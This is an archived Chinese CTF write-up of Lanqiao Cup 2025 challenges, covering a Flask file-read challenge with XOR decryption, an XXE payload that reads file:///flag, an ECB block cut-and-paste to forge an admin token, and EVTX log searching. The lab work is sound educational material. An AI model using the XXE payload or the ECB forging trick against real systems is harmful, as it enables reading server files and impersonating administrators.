---
title: 蓝桥杯2025 wp
author: enoch
blog_name: ENOCH-lyn Blog
blog_url: https://enoch.host/
source_url: https://enoch.host/archives/lanqiaobei2025-wp
published_at: '2025-04-26'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- wp
summary: flowzip 一把梭了 enigma 给的是赛博厨子，那用赛博厨子解密即可
license: 版权归原作者所有
content_hash: sha256:36ae5c896cd64ed82cab53a47ecf254ab00932ad983ee5b1d3d0690989d9c1af
---

> **原文标题**：蓝桥杯2025 wp
> **作者 / 博客**：enoch（[ENOCH-lyn Blog](https://enoch.host/)）
> **原文链接**：<https://enoch.host/archives/lanqiaobei2025-wp>
> **发布日期**：2025-04-26 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

发表于
*2025-04-26*

更新于
*2026-03-
15*

作者
*ENOCH*

*15~19 分钟*
阅读

## **flowzip**

一把梭了

![](./images/01.webp)

## **enigma**

给的是赛博厨子，那用赛博厨子解密即可

![](./images/02.webp)

`HELLO CTFER THISI SAMES SAGEF ORYOU`

## **黑客密室逃脱**

获取app.py

```python
import os
from flask import Flask, request, render_template
from config import *
# author: gamelab
​
app = Flask(__name__)
​
# 模拟敏感信息
sensitive_info = SENSITIVE_INFO
​
# 加密密钥
encryption_key = ENCRYPTION_KEY
​
def simple_encrypt(text, key):
    encrypted = bytearray()
    for i in range(len(text)):
        char = text[i]
        key_char = key[i % len(key)]
        encrypted.append(ord(char) + ord(key_char))
    return encrypted.hex()
​
encrypted_sensitive_info = simple_encrypt(sensitive_info, encryption_key)
​
# 模拟日志文件内容
log_content = f"用户访问了 /secret 页面，可能试图获取 {encrypted_sensitive_info}"
​
# 模拟隐藏文件内容
hidden_file_content = f"解密密钥: {encryption_key}"
​
# 指定安全的文件根目录
SAFE_ROOT_DIR = os.path.abspath('/app')
with open(os.path.join(SAFE_ROOT_DIR, 'hidden.txt'), 'w') as f:
    f.write(hidden_file_content)
​
@app.route('/')
def index():
    return render_template('index.html')
​
@app.route('/logs')
def logs():
    return render_template('logs.html', log_content=log_content)
​
@app.route('/secret')
def secret():
    return render_template('secret.html')
​
@app.route('/file')
def file():
    file_name = request.args.get('name')
    if not file_name:
        return render_template('no_file_name.html')
    full_path = os.path.abspath(os.path.join(SAFE_ROOT_DIR, file_name))
    if not full_path.startswith(SAFE_ROOT_DIR) or 'config' in full_path:
        return render_template('no_premission.html')
    try:
        with open(full_path, 'r') as f:
            content = f.read()
        return render_template('file_content.html', content=content)
    except FileNotFoundError:
        return render_template('file_not_found.html')
​
if __name__ == '__main__':
    app.run(debug=True, host='0.0.0.0')
```

hidden.txt

```
解密密钥: secret_key3624
```

解密即可

```python
encryption_key = "secret_key3624"
def simple_encrypt(text, key):
    encrypted = bytearray()
    for i in range(len(text)):
        char = text[i]
        key_char = key[i % len(key)]
        encrypted.append(ord(char) + ord(key_char))
    return encrypted.hex()
def simple_decrypt(encrypted_text, key):
    decrypted = bytearray()
    encrypted_bytes = bytes.fromhex(encrypted_text)
    for i in range(len(encrypted_bytes)):
        byte = encrypted_bytes[i]
        key_char = key[i % len(key)]
        decrypted.append(byte - ord(key_char))
    return decrypted.decode('utf-8')
enc="d9d1c4d9e0aac5a4caa969989661d4cbc8a392a898cdc7a66c6d679aa09a9ca4cbab98a1c6af636668b1"
flag= simple_decrypt(enc, encryption_key)
print(flag)
```

flag{6f9e06bd-afe1-49bb-975f-592f796a6006}

## **xml**

```xml
<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE creds [
<!ENTITY goodies SYSTEM "file:///flag"> ]>
<creds>&goodies;</creds>
```

然后即可拿到flag

## **shadow**

打断点

![](./images/03.webp)

然后看寄存器即可

![](./images/04.webp)

## **ECB**

先用AAAAAAAAAAAAAAAAadmin注册

得到密文KW7riR/XPwngxZyZVMhtk7hAuF3tGSMt5sLqai55nNE=

base64出hex然后取出后16位进行base64编码

```python
import base64

base="KW7riR/XPwngxZyZVMhtk7hAuF3tGSMt5sLqai55nNE="
ciphertext = base64.b64decode(base)
# 取后16字节
ciphertext = ciphertext[-16:]
ciphertext = base64.b64encode(ciphertext).decode()
print(ciphertext)
```

## **EVTX**

先导出为`xml`

搜索所有.后面的内容

```python
# 打开文件
import os
​
import random
​
file = "C:\\Users\\Lenovo\\Downloads\\e.xml"
if os.path.exists(file):
    with open(file, 'r',encoding="utf8") as f:
        content = f.read()
​
#搜索所有.并输出.后的3位,并且去重
import re
pattern = r'\.(\w{3})'
matches = re.findall(pattern, content)
matches = set(matches)  # 去重
print(matches)  # 打印结果
```

`{'exe', '000', '168', 'com', 'mic', 'doc', '100'}`

注意到doc，定位原文得到

`C:\Admin\confidential.docx`

[wp](/categories/wp)

[wp](/tags/wp)

许可协议:
[CC BY 4.0](https://creativecommons.org/licenses/by/4.0/)

分享

### 相关文章

[6月 7, 2026

#### 京麒CTF2026 Web 出题小记

这次出了ColorNote和NoteBoard两道题 依旧被非预期，，， ColorNote本意是打悬空标记注入，使用utf-16编码绕过谷歌浏览器限制 但被CSSLeak给非预期了，在12s的bot窗口内按位泄露token，，， 下次应该把token改长一点（ 以下是出题时写的WP： ColorN](/archives/jqctf-2026)

[5月 11, 2026

#### ACTF 2026 web 部分

CTF越来越没意思了，已经几乎纯AI了 AI越强就越要防AI，于是题目愈发变难，人类也无能为力，最后还是交给AI 至于人类何去何从？希腊奶 12307 看 Dockerfile： COPY --chmod=0600 --chown=root:root flag /flag
...
chown roo](/archives/actf-2026-web)

[3月 15, 2026

#### DesCTF 2026 WP

一个小队去打，最终是拿了三等奖（总榜第五） Misc infrared_code 题目给了一段智能电视遥控器的红外指令数据，以及一张电视输入界面的截图 先看红外数据，可以发现里面大量重复出现几类命令码。结合附件里的电视型号资料，可以把几个关键按键对上： 16 对应 Up](/archives/desctf-2026-wp)

[下一篇

tryhackme靶场之Rabbit Hole](/archives/tryhackme-rabbit-hole)
[上一篇

YNUCTF2025 wp](/archives/ynuctf-2025-wp)
